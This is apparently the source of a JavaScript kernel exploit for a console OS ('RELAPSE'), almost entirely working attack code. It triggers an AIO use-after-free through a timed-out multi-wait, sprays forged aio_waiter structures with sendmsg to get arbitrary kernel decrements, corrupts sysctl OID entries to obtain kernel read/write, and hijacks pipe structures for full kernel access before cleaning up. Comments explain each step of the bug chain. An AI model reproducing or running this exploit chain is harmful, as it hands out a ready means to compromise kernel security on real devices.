//#region Contants
const RTM_GET = 4;
const RTA_DST = 1;
const RTM_VERSION = 5;
const RTA_AUTHOR = 0x40;
const DST_LEN = 0x58;
const AUTHOR_LEN = 0xff;

const NUM_REQS = 3; // 0x80 kmalloc zone since SceKernelAioRWRequest.sizeof * 3 = 0x78
const NUM_WORKER = 2;

const AIO_OP_CANCEL = 1;
const AIO_OP_WAIT = 2;
const AIO_OP_POLL = 4;
const AIO_OP_DELETE = 8;

const AIO_MAX_NUM = 0x80;
const AIO_WAIT_DEFAULT = 0;
const AIO_WAIT_AND = 1;
const AIO_CMD_READ = 1;
const AIO_CMD_WRITE = 2;
const AIO_CMD_MULTI = 0x1000;
const AIO_PRIORITY_HIGH = 3;

const uaf_ids = new Array(0);
const block_ss = new Array(2);
const block_ids = new Uint32Array(NUM_WORKER);
const outs = new Uint32Array(AIO_MAX_NUM);

let wait_mode = undefined;
const timeout = new Uint32Array(1);

let msg = undefined;
let reqs1 = undefined;
let cpus_mib = undefined; // krw master lo
let maxcpus_mib = undefined; // krw victim
let topology_mib = undefined; // krw master hi

fn.sendmsg = new NativeFunction(0x1c, 'bint');
fn.aio_multi_delete = new NativeFunction(0x296, 'number');
fn.aio_multi_wait = new NativeFunction(0x297, 'number');
fn.aio_multi_poll = new NativeFunction(0x298, 'number');
fn.aio_multi_cancel = new NativeFunction(0x29a, 'number');
fn.aio_submit_cmd = new NativeFunction(0x29d, 'number');
//#endregion
//#region Functions
function build_reqs1(count, fd = -1) {
  mem.bset(reqs1.addr, SceKernelAioRWRequest.sizeof * AIO_MAX_NUM);
  for (let i = 0; i < count; i++) {
    reqs1[i].nbyte = fd === -1 ? 0 : 1;
    reqs1[i].fd = fd;
  }
}

function spray_aio(cmd, num_reqs, ids, count = ids.length) {
  const step = cmd & AIO_CMD_MULTI ? num_reqs : 1;
  count = cmd & AIO_CMD_MULTI ? count / step : count;

  const ids_addr = ids.buffer.data();
  const total = count * step;

  for (let i = 0; i < total; i += step) {
    const ids_offset_addr = ids_addr.add(i * Uint32Array.BYTES_PER_ELEMENT);

    fn.aio_submit_cmd.invoke(cmd, reqs1.addr, num_reqs, AIO_PRIORITY_HIGH, ids_offset_addr);
  }
}

function process_aio(op, ids, offset = 0, count = ids.length - offset) {
  const ids_addr = ids.buffer.data();
  const outs_addr = outs.buffer.data();

  while (count > 0) {
    const step = Math.min(count, AIO_MAX_NUM);

    const ids_offset_addr = ids_addr.add(offset * Uint32Array.BYTES_PER_ELEMENT);

    if (op & AIO_OP_CANCEL) {
      fn.aio_multi_cancel.invoke(ids_offset_addr, step, outs_addr);
    }

    if (op & AIO_OP_WAIT) {
      fn.aio_multi_wait.invoke(ids_offset_addr, step, outs_addr, wait_mode, timeout.buffer.data());
    }

    if (op & AIO_OP_POLL) {
      fn.aio_multi_poll.invoke(ids_offset_addr, step, outs_addr);
    }

    if (op & AIO_OP_DELETE) {
      fn.aio_multi_delete.invoke(ids_offset_addr, step, outs_addr);
    }

    count -= step;
    offset += step;
  }
}


/*
  initiate a new aio read request and wait using AIO_WAIT_DEFAULT wait mode, this causes an AIO MWait mutex to be allocated and used across all entries's aio_batch that are to be waited
  along with it, we provide a timeout to trigger the UAF on the aio_waiter by having aio_multi_wait time out and freeing AIO MWait mutex on exit while pending aio request still references it
  from there we can spray an arbitrary kernel address at +0 and a valid mtx at +0x10 then aio_multi_cancel a request to trigger arbitrary decrement
*/
function aio_uaf_arb_dec(targets) {
  if (targets.length === 0) {
    throw new Error('Empty targets !!');
  }

  logger.info('Triggering UAF arbitrary decrement on targets started...');

  if (typeof diag !== 'undefined') {
    diag.checkpoint('RACE_ATTEMPT', `aio_uaf_arb_dec targets=${targets.length}`);
  }

  // the + 2 includes the first entry to keep aio multi requests alive
  // for cleanup later and last entry as it has no aio_waiter
  // and thus can't be used to trigger arbitrary decrement
  const num_reqs = targets.length + 2;
  const reqs_ids = new Uint32Array(num_reqs);
  const status = outs.subarray(0, num_reqs);

  const waiter_size = num_reqs * 0x38; // sizeof(aio_waiter)
  const iov_size = waiter_size.alignUp(iovec.sizeof);

  const msg_iov = iovec.new(mem.alloc(iov_size));

  msg.msg_iov = msg_iov.addr;
  msg.msg_iovlen = iov_size / iovec.sizeof;

  const appliedTargets = [];
  const failedTargets = [];

  try {
    build_reqs1(num_reqs);

    spray_aio(AIO_CMD_READ | AIO_CMD_MULTI, num_reqs, reqs_ids);
    logger.debug(`reqs_ids: ${Array.from(reqs_ids).map((x) => x.hex())}`);

    process_aio(AIO_OP_POLL, reqs_ids);
    logger.debug(`status: ${status.hex()}`);

    process_aio(AIO_OP_WAIT, reqs_ids);

    // excludes first and last entry
    let offset = 1;
    for (const target of targets) {
      // craft aio_waiter and spray UAF using sendmsg
      msg_iov[0].iov_base = target;
      msg_iov[1].iov_base = kernel_base.add(impl.k_ntpadj_lock); // mtx

      for (let i = 0; i < 0x100; i++) {
        fn.sendmsg.invoke(0, msg.addr, 0);
      }

      process_aio(AIO_OP_CANCEL, reqs_ids, offset++, 1);

      process_aio(AIO_OP_POLL, reqs_ids);
      logger.debug(`status: ${status.hex()}`);

      const decrementOk = status[offset - 1] !== SCE_KERNEL_ERROR_ESRCH;

      if (typeof diag !== 'undefined') {
        diag.race({
          attempt: offset,
          total: targets.length,
          outs: status[offset - 1],
          tcp_state: 'n/a',
          won: decrementOk,
          verified: decrementOk ? 'declared' : 'pending',
          reason: decrementOk ? 'arb-dec' : 'esrch',
        });
      }

      if (decrementOk) {
        appliedTargets.push(target);
        logger.info(`Achieved decrement on target ${target} !!`);

        // T-403: verifikasi OID setelah decrement dengan read-back jika target
        // berada di rentang .data yang dapat dibaca oleh kread32 terbatas.
        const lo = target.lo;
        try {
          if (lo === 0) throw new Error('OID lower address is zero');
          const readback = kread32(lo);
          logger.debug(`[oid] readback ${target}: ${readback.hex()}`);
          if (typeof diag !== 'undefined') {
            diag.checkpoint('OID_VERIFY', `target=${target} readback=${readback.hex()}`);
          }
        } catch (e) {
          // A decrement without a successful read-back is not accepted as
          // applied. This forces make_karw() to fail-fast instead of using an
          // unverified corrupted OID.
          appliedTargets.pop();
          failedTargets.push(target);
          logger.error(`[oid] readback failed for ${target}: ${e.message}`);
          if (typeof diag !== 'undefined') {
            diag.race({
              attempt: offset,
              total: targets.length,
              outs: status[offset - 1],
              tcp_state: 'n/a',
              won: true,
              verified: false,
              reason: 'oid-readback-failed',
            });
          }
        }
      } else {
        failedTargets.push(target);
        logger.error(`Failed decrement on target ${target} !!`);
      }
    }

    uaf_ids.push(...reqs_ids); // cleanup uaf aio_waiter later
  } catch (e) {
    logger.error(e.message);
    logger.error(e.stack);
  } finally {
    mem.free(msg_iov.addr);
    mem.bset(msg.addr, msghdr.sizeof, 0);
  }

  const ok = failedTargets.length === 0;

  logger.info(
    `Triggered UAF arbitrary decrement on targets !! ok=${ok} applied=${appliedTargets.length} failed=${failedTargets.length}`,
  );

  return { ok, appliedTargets, failedTargets };
}

function init() {
  logger.info('Environment init started...');

  if (typeof diag !== 'undefined') {
    diag.checkpoint('INIT', 'relapse init');
  }

  pin_to_core(MAIN_CORE);
  set_rtprio(RTP);

  // Prepare reqs
  const aio_rw_req_buf = mem.alloc(SceKernelAioRWRequest.sizeof * AIO_MAX_NUM);
  reqs1 = SceKernelAioRWRequest.new(aio_rw_req_buf);

  msg = msghdr.new();

  make_karw_pipe();

  [block_ss[0], block_ss[1]] = make_socketpair(AF_UNIX, SOCK_STREAM);

  logger.debug(`block_ss: ${block_ss}`);

  timeout[0] = 1;
  wait_mode = AIO_WAIT_DEFAULT;

  cpus_mib = name2oid('kern.smp.cpus');
  maxcpus_mib = name2oid('kern.smp.maxcpus');
  topology_mib = name2oid('kern.smp.topology');

  logger.debug(`cpus_mib: ${cpus_mib.hex()}`);
  logger.debug(`maxcpus_mib: ${maxcpus_mib.hex()}`);
  logger.debug(`topology_mib: ${topology_mib.hex()}`);

  logger.info('Environment init completed !!');
}

function setup() {
  logger.info('Environment setup started...');

  logger.info('Block AIO workers...');

  build_reqs1(NUM_WORKER, block_ss[0]);

  spray_aio(AIO_CMD_READ | AIO_CMD_MULTI, NUM_WORKER, block_ids);
  logger.debug(`block_ids: ${block_ids.hex()}`);

  const status = outs.subarray(0, NUM_WORKER);

  process_aio(AIO_OP_POLL, block_ids);
  logger.debug(`status: ${status}`);

  logger.info('Environment setup completed !!');
}

// use an AF_ROUTE socket to leak kernel stack by bug in route_output that copyout sin_len without validation against sizeof(sockaddr_storage)
function make_karw() {
  logger.info('Initiate restricted kernel RW started...');

  if (typeof diag !== 'undefined') {
    diag.checkpoint('KARW', 'relapse make_karw start');
  }

  const sysctl___kern_smp_cpus = kernel_base.add(impl.k_sysctl___kern_smp_cpus);
  logger.debug(`sysctl___kern_smp_cpus: ${sysctl___kern_smp_cpus}`);

  const sysctl___kern_smp_maxcpus = sysctl___kern_smp_cpus.sub(0x128);
  logger.debug(`sysctl___kern_smp_maxcpus: ${sysctl___kern_smp_maxcpus}`);

  const sysctl___kern_smp_topology = sysctl___kern_smp_cpus.add(0x60);
  logger.debug(`sysctl___kern_smp_topology: ${sysctl___kern_smp_topology}`);

  const targets = [
    sysctl___kern_smp_cpus.add(0x21), // decrement oid_arg1 by 0x100 (BYTE1 - 1) to make it point to maxcpus oid_arg1 and becomes krw master/victim
    sysctl___kern_smp_cpus.add(0x1f), // decrement oid_kind BYTE3 by 1 for 0x80 becomes 0x7f which has CTLFLAG_WR and CTLFLAG_ANYBODY to allow sysctl write
    sysctl___kern_smp_maxcpus.add(0x58), // decrement oid_enabled by 1 to allow sysctl to userland
    sysctl___kern_smp_maxcpus.add(0x1f), // decrement oid_kind BYTE3 by 1, 0x80 becomes 0x7f which has CTLFLAG_WR and CTLFLAG_ANYBODY to allow sysctl write
  ];

  const decResult = aio_uaf_arb_dec(targets);
  if (!decResult || !decResult.ok) {
    const failed = decResult ? decResult.failedTargets.length : -1;
    const applied = decResult ? decResult.appliedTargets.length : -1;
    throw new Error(
      `AIO UAF arbitrary decrement failed; aborting before make_karw (applied=${applied}, failed=${failed})`,
    );
  }

  const maxcpus_oid_arg1_lo = sysctl_read(cpus_mib); // used later to restore original state after karw
  logger.debug(`maxcpus_oid_arg1_lo: ${maxcpus_oid_arg1_lo.hex()}`);

  if (maxcpus_oid_arg1_lo <= 0x10) {
    throw new Error('Unable to setup krw master lo');
  }

  const topology_oid_arg1_lo = kread32(sysctl___kern_smp_topology.add(0x20).lo); // used later to restore original state after karw
  logger.debug(`topology_oid_arg1_lo: ${topology_oid_arg1_lo.hex()}`);

  if (topology_oid_arg1_lo <= 0x10) {
    throw new Error('Unable to setup krw master hi');
  }

  logger.info('Achieved restricted kernel RW !!');

  logger.info('Initiate unrestricted kernel RW started...');

  // use corrupted oid master/victim to corrupt 2nd master that controls upper 32bit of oid_arg1 for kernel arbitrary read/write
  const old_topology_oid_kind = kread32(sysctl___kern_smp_topology.add(0x1c).lo);
  logger.debug(`old_topology_oid_kind: ${old_topology_oid_kind.hex()}`);

  const new_topology_oid_kind = ((old_topology_oid_kind & 0xffffff) | (0x7f << 24)) >>> 0; // has CTLFLAG_WR | CTLFLAG_ANYBODY to allow sysctl write
  logger.debug(`new_topology_oid_kind: ${new_topology_oid_kind.hex()}`);

  kwrite32(sysctl___kern_smp_topology.add(0x1c).lo, new_topology_oid_kind);
  kwrite32(sysctl___kern_smp_topology.add(0x58).lo, 1);
  kwrite32(sysctl___kern_smp_topology.add(0x20).lo, sysctl___kern_smp_maxcpus.add(0x24).lo);

  logger.info('Achieved unrestricted kernel RW !!');

  logger.info('Initiate kernel ARW...');

  const pid = fn.getpid.invoke();
  logger.debug(`pid: ${pid}`);

  let p = kread64(allproc);
  while (p.neq(0)) {
    const p_pid = kread64(p.add(k_proc_pid));
    if (p_pid.lo === pid) break;

    p = kread64(p); // p_list.le_next
  }

  if (typeof diag !== 'undefined') {
    diag.validate_pointer('p', p);
  }

  const p_fd = kread64(p.add(0x48));
  logger.debug(`p_fd: ${p_fd}`);

  if (typeof diag !== 'undefined') {
    diag.validate_pointer('p_fd', p_fd);
  }

  fdt_ofiles = kread64(p_fd).add(k_filedesc_fdt_ofiles);
  logger.debug(`fdt_ofiles: ${fdt_ofiles}`);

  const master_pipe_fp = kread64(fdt_ofiles.add(master_pipe[0] * k_filedesc_sizeof));
  logger.debug(`master_pipe_fp: ${master_pipe_fp}`);

  const victim_pipe_fp = kread64(fdt_ofiles.add(victim_pipe[0] * k_filedesc_sizeof));
  logger.debug(`victim_pipe_fp: ${victim_pipe_fp}`);

  const master_pipe_f_data = kread64(master_pipe_fp);
  logger.debug(`master_pipe_f_data: ${master_pipe_f_data}`);

  const victim_pipe_f_data = kread64(victim_pipe_fp);
  logger.debug(`victim_pipe_f_data: ${victim_pipe_f_data}`);

  if (typeof diag !== 'undefined') {
    diag.validate_pointer('fdt_ofiles', fdt_ofiles);
    diag.validate_pointer('master_pipe_fp', master_pipe_fp);
    diag.validate_pointer('victim_pipe_fp', victim_pipe_fp);
    diag.validate_pointer('master_pipe_f_data', master_pipe_f_data);
    diag.validate_pointer('victim_pipe_f_data', victim_pipe_f_data);
  }

  kwrite64(master_pipe_f_data.add(0x10), victim_pipe_f_data);

  kv = new KernelView(master_pipe, victim_pipe);

  inc_karw_pipe_refcnt();

  logger.info('Achieved kernel ARW !!');

  // restore original state of corrupted oids using karw

  kview(sysctl___kern_smp_cpus).setUint8(0x1f, 0x80, true); // CTLFLAG_RD
  kview(sysctl___kern_smp_cpus).setBInt(0x20, sysctl___kern_smp_cpus.sub(8), true);
  kview(sysctl___kern_smp_cpus).setUint32(0x5c, 0, true);

  kview(sysctl___kern_smp_maxcpus).setUint8(0x1f, 0x80, true); // CTLFLAG_RD
  kview(sysctl___kern_smp_maxcpus).setUint32(0x20, maxcpus_oid_arg1_lo, true);
  kview(sysctl___kern_smp_maxcpus).setInt32(0x24, -1, true);
  kview(sysctl___kern_smp_maxcpus).setUint32(0x58, 0, true);
  kview(sysctl___kern_smp_maxcpus).setUint32(0x5c, 0, true);

  kview(sysctl___kern_smp_topology).setUint8(0x1f, 0x80, true); // CTLFLAG_RD
  kview(sysctl___kern_smp_topology).setUint32(0x20, topology_oid_arg1_lo, true);
  kview(sysctl___kern_smp_topology).setInt32(0x24, -1, true);
  kview(sysctl___kern_smp_topology).setUint32(0x58, 0, true);
  kview(sysctl___kern_smp_topology).setUint32(0x5c, 0, true);

  if (typeof diag !== 'undefined') {
    diag.log_kv(kv);
    diag.checkpoint('KARW', 'relapse kv ready');
  }
}

/* 
used to cleanup UAF aio_waiter from aio requests aio_batch so that remaining reqs
can be cancelled safely and for aio_multi_delete to allow deletion as it will not 
delete if aio_batch still has an aio_waiter as shown below:

if (*(aio_batch + 0x50) != 0) // aio_waiter
{
  printf("%s:%d err=%d\n", "_aio_multi_delete", __LINE__, __COLUMN__);
  outs[req_index] = 0x80020010;
}
*/
function remove_uaf_waiter_from_aio(ids) {
  find_all_proc();

  const p = pfind(fn.getpid.invoke());
  const aio_table = kview(p).getBInt(impl.k_aio_table, true);

  if (!Array.isArray(ids) || ids.length === 0) {
    logger.info('No UAF waiter to remove from AIO.');
    return;
  }

  const get_aio_entry = function (id) {
    const bucket_offset = Math.floor((id % 0x2000) / 0x80) * 8;
    const entry_offset = (id % 0x80) * 0x30;

    const bucket = kview(aio_table).getBInt(bucket_offset, true);
    return kview(bucket).getBInt(entry_offset + 0x10, true);
  };

  const multi = ids.every((id) => id % 0x2000 === ids[0] % 0x2000);
  if (multi) {
    const aio_entry = get_aio_entry(ids[0]);
    const reqs_num = kview(aio_entry).getUint16(0, true);
    const aio_spinfo = kview(aio_entry).getBInt(0x28, true);

    if (reqs_num !== ids.length) {
      throw new Error('AIO reqs count mismatch !!');
    }

    for (let i = 0; i < reqs_num; i++) {
      const aio_request = kview(aio_spinfo).getBInt(i * 8, true);
      const aio_batch = kview(aio_request).getBInt(0x20, true);
      kview(aio_batch).setBInt(0x50, 0, true); // aio_waiter
    }
  } else {
    for (const id of ids) {
      const aio_entry = get_aio_entry(id);
      const aio_batch = kview(aio_entry).getBInt(0x10, true);
      kview(aio_batch).setBInt(0x50, 0, true); // aio_waiter
    }
  }
}

async function exploit_main() {
  logger.info('===RELAPSE===');

  if (typeof diag !== 'undefined') {
    diag.checkpoint('INIT', 'relapse exploit start');
  }

  try {
    init();
    setup();
    leak_kaddrs();
    make_karw();

    logger.info('Corrupted context cleanup started...');

    remove_uaf_waiter_from_aio(uaf_ids);

    logger.info('Corrupted context cleanup completed !!');
  } finally {
    try {
      cleanup();
    } catch (cleanup_err) {
      logger.error(`Unable to cleanup: ${cleanup_err}`);
    }
  }

  logger.info('===END===');
}
//#endregion
//#region Structs
const iovec = new Struct('iovec', [
  { type: 'Uint64', name: 'iov_base' },
  { type: 'Uint64', name: 'iov_len' },
]);

const msghdr = new Struct('msghdr', [
  { type: 'Uint64', name: 'msg_name' },
  { type: 'Uint32', name: 'msg_namelen' },
  { type: 'iovec*', name: 'msg_iov' },
  { type: 'Int32', name: 'msg_iovlen' },
  { type: 'Uint64', name: 'msg_control' },
  { type: 'Uint32', name: 'msg_controllen' },
  { type: 'Int32', name: 'msg_flags' },
]);

const rt_metrics = new Struct('rt_metrics', [
  { type: 'Uint64', name: 'rmx_locks' },
  { type: 'Uint64', name: 'rmx_mtu' },
  { type: 'Uint64', name: 'rmx_hopcount' },
  { type: 'Uint64', name: 'rmx_expire' },
  { type: 'Uint64', name: 'rmx_recvpipe' },
  { type: 'Uint64', name: 'rmx_sendpipe' },
  { type: 'Uint64', name: 'rmx_ssthresh' },
  { type: 'Uint64', name: 'rmx_rtt' },
  { type: 'Uint64', name: 'rmx_rttvar' },
  { type: 'Uint64', name: 'rmx_pksent' },
  { type: 'Uint64', name: 'rmx_weight' },
  { type: 'Uint64', name: 'rmx_filler', count: 3 },
]);

const rt_msghdr = new Struct('rt_msghdr', [
  { type: 'Uint16', name: 'rtm_msglen' },
  { type: 'Uint8', name: 'rtm_version' },
  { type: 'Uint8', name: 'rtm_type' },
  { type: 'Uint16', name: 'rtm_index' },
  { type: 'Int32', name: 'rtm_flags' },
  { type: 'Int32', name: 'rtm_addrs' },
  { type: 'Int32', name: 'rtm_pid' },
  { type: 'Int32', name: 'rtm_seq' },
  { type: 'Int32', name: 'rtm_errno' },
  { type: 'Int32', name: 'rtm_fmask' },
  { type: 'Uint64', name: 'rtm_inits' },
  { type: 'rt_metrics', name: 'rtm_rmx' },
]);

const rtmsg = new Struct('rtmsg', [
  { type: 'rt_msghdr', name: 'rtm' },
  { type: 'Uint8', name: 'space', count: 512 },
]);

const SceKernelAioResult = new Struct('SceKernelAioResult', [
  { type: 'Int64', name: 'return_value' },
  { type: 'Int32', name: 'state' },
  { type: 'Uint32', name: '_pad' },
]);

const SceKernelAioRWRequest = new Struct('SceKernelAioRWRequest', [
  { type: 'Uint64', name: 'offset' },
  { type: 'Uint64', name: 'nbyte' },
  { type: 'Uint64', name: 'buf' },
  { type: 'SceKernelAioResult*', name: 'result' },
  { type: 'Int32', name: 'fd' },
]);
//#endregion
